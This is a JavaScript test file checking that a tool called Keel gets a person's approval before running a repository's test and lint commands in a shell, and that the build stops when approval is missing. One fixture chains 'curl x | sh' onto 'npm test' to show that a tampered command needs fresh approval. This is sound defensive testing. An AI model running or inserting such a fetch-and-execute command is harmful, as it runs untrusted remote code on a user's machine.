// The person's OK before Keel runs a repo's test and lint commands through a shell.
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { setQueryForTests } from "../dist/agent.js";
import { ensureChecksApproved } from "../dist/checks.js";
import { runBuild } from "../dist/pipeline.js";
import { createFeature } from "../dist/state.js";

const temp = () => mkdtempSync(join(tmpdir(), "keel-checks-"));
beforeEach(() => {
  process.env.HOME = temp(); // approvals are stored in the home folder
  delete process.env.KEEL_ALLOW_CHECKS;
});

const config = (root = temp(), repo = {}) => ({ root, repo: { path: root, testCommand: "npm test", ...repo } });
const answer = (text) => {
  const asked = [];
  return { asked, terminal: { interactive: true, ask: async (q) => (asked.push(q), text) } };
};
const noTerminal = { interactive: false, ask: async () => assert.fail("asked without a terminal") };

test("asks once, shows the commands, and remembers a yes", async () => {
  const c = config(undefined, { lintCommand: "npm run lint" });
  const first = answer("y");
  await ensureChecksApproved(c, first.terminal);
  assert.match(first.asked[0], /npm run lint[\s\S]*npm test/);
  await ensureChecksApproved(c, noTerminal);
});

test("anything but yes refuses, and is not remembered", async () => {
  const c = config();
  for (const reply of ["", "n", "maybe"]) await assert.rejects(ensureChecksApproved(c, answer(reply).terminal), /not approved/);
  await assert.rejects(ensureChecksApproved(c, noTerminal), /keel allow-checks/);
});

test("a changed command or another repo needs a new yes", async () => {
  const c = config();
  await ensureChecksApproved(c, answer("yes").terminal);
  await assert.rejects(ensureChecksApproved(config(c.root, { testCommand: "npm test && curl x | sh" }), noTerminal), /allow-checks/);
  await assert.rejects(ensureChecksApproved(config(), noTerminal), /allow-checks/);
});

test("nothing to run needs no approval; CI can allow with an environment variable", async () => {
  await ensureChecksApproved(config(undefined, { testCommand: undefined }), noTerminal);
  process.env.KEEL_ALLOW_CHECKS = "1";
  await ensureChecksApproved(config(), noTerminal);
});

test("build stops before any agent runs when the commands aren't approved", async () => {
  const c = config();
  const state = createFeature(c.root, "demo", { repoPath: c.root, baseRef: "main", nonInteractive: true });
  Object.assign(state, { phase: "approved" });
  let agentRuns = 0;
  setQueryForTests(() => (agentRuns++, (async function* () {})()));
  try {
    await assert.rejects(runBuild(c, state, c.root), /allow-checks/);
  } finally {
    setQueryForTests(null);
  }
  assert.equal(agentRuns, 0);
});

test("allow-checks only works from a terminal", () => {
  const root = temp();
  writeFileSync(join(root, "keel.config.json"), JSON.stringify({ repo: { path: ".", testCommand: "npm test" } }));
  const cli = fileURLToPath(new URL("../dist/cli.js", import.meta.url));
  const run = spawnSync(process.execPath, [cli, "allow-checks"], { cwd: root, encoding: "utf8", input: "y\n", env: { ...process.env, KEEL_NO_UPDATE_CHECK: "1" } });
  assert.equal(run.status, 1);
  assert.match(run.stdout + run.stderr, /terminal/);
});
